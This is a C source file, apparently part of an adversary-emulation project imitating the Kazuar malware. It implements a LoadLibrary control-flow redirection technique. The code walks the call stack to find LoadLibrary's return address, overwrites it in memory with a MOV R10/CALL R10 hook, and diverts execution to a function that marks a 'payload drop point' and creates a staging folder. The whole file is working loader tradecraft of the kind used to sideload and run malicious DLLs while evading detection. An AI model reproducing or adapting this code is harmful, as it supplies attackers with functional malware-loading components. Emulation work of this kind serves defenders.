// control_flow.c — LoadLibrary Control Flow Redirection
// Source: https://github.com/TheEnergyStory/LoadLibraryControlFlowRedirection
// License: BSD-3-Clause
// Technique: stack walk + return address hook + MOV R10; CALL R10
#include "global.h"

#ifdef ENABLE_CONTROL_FLOW_REDIRECT

LPVOID   g_lpSavedBytes = NULL;
UINT_PTR g_pReturnLoadLibrary = 0;
UINT_PTR g_pTargetAddress = 0;
// g_pNearTargetAddress is defined in target.asm (.data section)

typedef PVOID(__stdcall* PSYM_FUNCTION_TABLE_ACCESS64)(HANDLE, DWORD64);
typedef DWORD64(__stdcall* PSYM_GET_MODULE_BASE64)(HANDLE, DWORD64);
typedef struct {
    PSYM_FUNCTION_TABLE_ACCESS64 pSymFunctionTableAccess64;
    PSYM_GET_MODULE_BASE64       pSymGetModuleBase64;
} DbgHelpFunctions;

static BOOL GetDbgHelpFunctionPointers(DbgHelpFunctions* out) {
    if (!out) return FALSE;
    HMODULE hDbg = LoadLibraryA("dbghelp.dll");
    if (!hDbg) { DebugLogEx("[-] Could not load dbghelp.dll", TRUE); return FALSE; }
    out->pSymFunctionTableAccess64 = (PSYM_FUNCTION_TABLE_ACCESS64)GetProcAddress(hDbg, "SymFunctionTableAccess64");
    out->pSymGetModuleBase64       = (PSYM_GET_MODULE_BASE64)GetProcAddress(hDbg, "SymGetModuleBase64");
    return (out->pSymFunctionTableAccess64 && out->pSymGetModuleBase64);
}

UINT_PTR GetLoadLibraryReturnAddress() {
    UINT_PTR result = 0;
    DbgHelpFunctions funcs;
    LPCSTR szLoadLibrary = "LoadLibrary";
    LPCSTR szLoadLibraries[] = { "LoadLibraryA", "LoadLibraryW", "LoadLibraryExA", "LoadLibraryExW" };

    HANDLE hProcess = GetCurrentProcess();
    HANDLE hThread  = GetCurrentThread();

    if (!GetDbgHelpFunctionPointers(&funcs)) {
        DebugLog("[-] Failed to resolve dbghelp functions");
        return 0;
    }

    CONTEXT context = { 0 };
    context.ContextFlags = CONTEXT_FULL;
    RtlCaptureContext(&context);

    if (!SymInitialize(hProcess, NULL, TRUE)) {
        DebugLogEx("[-] SymInitialize failed", TRUE);
        return 0;
    }

    STACKFRAME64 sf = { 0 };
    sf.AddrPC.Offset    = context.Rip;    sf.AddrPC.Mode    = AddrModeFlat;
    sf.AddrFrame.Offset = context.Rsp;    sf.AddrFrame.Mode = AddrModeFlat;
    sf.AddrStack.Offset = context.Rsp;    sf.AddrStack.Mode = AddrModeFlat;

    BOOL fLoadLibrary = FALSE;

    while (TRUE) {
        BOOL ok = StackWalk64(IMAGE_FILE_MACHINE_AMD64, hProcess, hThread, &sf, &context,
                              NULL, (void*)funcs.pSymFunctionTableAccess64,
                              (void*)funcs.pSymGetModuleBase64, NULL);
        if (sf.AddrPC.Offset == 0) break;

        CHAR buf[sizeof(SYMBOL_INFO) + 256];
        PSYMBOL_INFO pSym = (PSYMBOL_INFO)buf;
        pSym->SizeOfStruct = sizeof(SYMBOL_INFO);
        pSym->MaxNameLen = 255;
        DWORD64 disp = 0;
        LPCSTR name = "<Unknown>";
        if (SymFromAddr(hProcess, sf.AddrPC.Offset, &disp, pSym))
            name = pSym->Name;

        if (!strncmp(szLoadLibrary, name, sizeof(szLoadLibrary)))
            fLoadLibrary = TRUE;
        if (!ok) { if (fLoadLibrary) break; }
        if (result) break;

        for (int i = 0; i < 4; i++) {
            if (strcmp(name, szLoadLibraries[i]) == 0) {
                DebugLog("[+] Found LoadLibrary return address");
                result = sf.AddrReturn.Offset;
                break;
            }
        }
    }

    SymCleanup(hProcess);
    return result;
}

LPVOID SaveOriginalBytes(LPCVOID lpAddr, SIZE_T cbSize) {
    LPVOID lpFinal = malloc(cbSize);
    LPVOID lpTemp  = malloc(cbSize);
    if (!lpFinal || !lpTemp) { free(lpFinal); free(lpTemp); return NULL; }

    if (memcpy_s(lpTemp, cbSize, lpAddr, cbSize) != 0) { free(lpFinal); free(lpTemp); return NULL; }

    DWORD dwOld = 0, dwDummy = 0;
    if (!VirtualProtect(lpFinal, cbSize, PAGE_EXECUTE_READWRITE, &dwOld)) { free(lpFinal); free(lpTemp); return NULL; }
    errno_t err = memcpy_s(lpFinal, cbSize, lpTemp, cbSize);
    VirtualProtect(lpFinal, cbSize, dwOld, &dwDummy);
    free(lpTemp);
    if (err != 0) { free(lpFinal); return NULL; }

    DebugLog("[+] Saved original bytes at return address");
    return lpFinal;
}

LPVOID SearchTargetAddress(LPCVOID lpStart) {
    BYTE buf[32];
    if (memcpy_s(buf, sizeof(buf), lpStart, sizeof(buf)) != 0) return NULL;

    UINT_PTR addr = (UINT_PTR)lpStart;
    for (SIZE_T i = 0; i < sizeof(buf); i++) {
        if (buf[i] == 0x50 && i + 1 < sizeof(buf) && buf[i + 1] == 0x56) {
            DebugLog("[+] Found opcode 0x50 0x56 (PUSH RAX, PUSH RSI)");
            return (LPVOID)addr;
        }
        addr++;
    }
    return NULL;
}

BOOL HookAtAddress(LPVOID lpPatch, LPVOID pTarget) {
    DWORD dwOld;
    if (!VirtualProtect(lpPatch, 13, PAGE_EXECUTE_READWRITE, &dwOld)) return FALSE;

    // MOV R10, <target>
    *(WORD*)((UINT_PTR)lpPatch) = 0xBA49;
    *(UINT_PTR*)((UINT_PTR)lpPatch + 2) = (UINT_PTR)g_pTargetAddress;
    // CALL R10
    *(BYTE*)((UINT_PTR)lpPatch + 10) = 0x41;
    *(BYTE*)((UINT_PTR)lpPatch + 11) = 0xFF;
    *(BYTE*)((UINT_PTR)lpPatch + 12) = 0xD2;

    DWORD dwDummy;
    VirtualProtect(lpPatch, 13, dwOld, &dwDummy);
    DebugLog("[+] Hooked return address (MOV R10 + CALL R10)");
    return TRUE;
}

BOOL UnhookAtAddress(LPCVOID lpSaved, LPVOID lpPatch, SIZE_T cbSize) {
    LPVOID lpTemp = malloc(cbSize);
    if (!lpTemp) return FALSE;
    if (memcpy_s(lpTemp, cbSize, lpSaved, cbSize) != 0) { free(lpTemp); return FALSE; }

    DWORD dwOld = 0, dwDummy = 0;
    if (!VirtualProtect(lpPatch, cbSize, PAGE_EXECUTE_READWRITE, &dwOld)) { free(lpTemp); return FALSE; }
    errno_t err = memcpy_s(lpPatch, cbSize, lpTemp, cbSize);
    VirtualProtect(lpPatch, cbSize, dwOld, &dwDummy);
    free(lpTemp);

    if (err == 0) DebugLog("[+] Restored original bytes (unhook)");
    return (err == 0);
}

VOID MainRedirectTargetFunction() {
    DebugLog("=== MainRedirectTargetFunction: Control flow redirected successfully ===");

#ifdef ENABLE_COM_FOLDER
    DebugLog("[*] Creating staging folder via COM Shell...");
    CreateFolderViaCOM(L"C:\\", L"KazuarSimStaging");
#endif

    DebugLog("[*] Stage 1 complete — payload drop point ready");
}

#endif // ENABLE_CONTROL_FLOW_REDIRECT
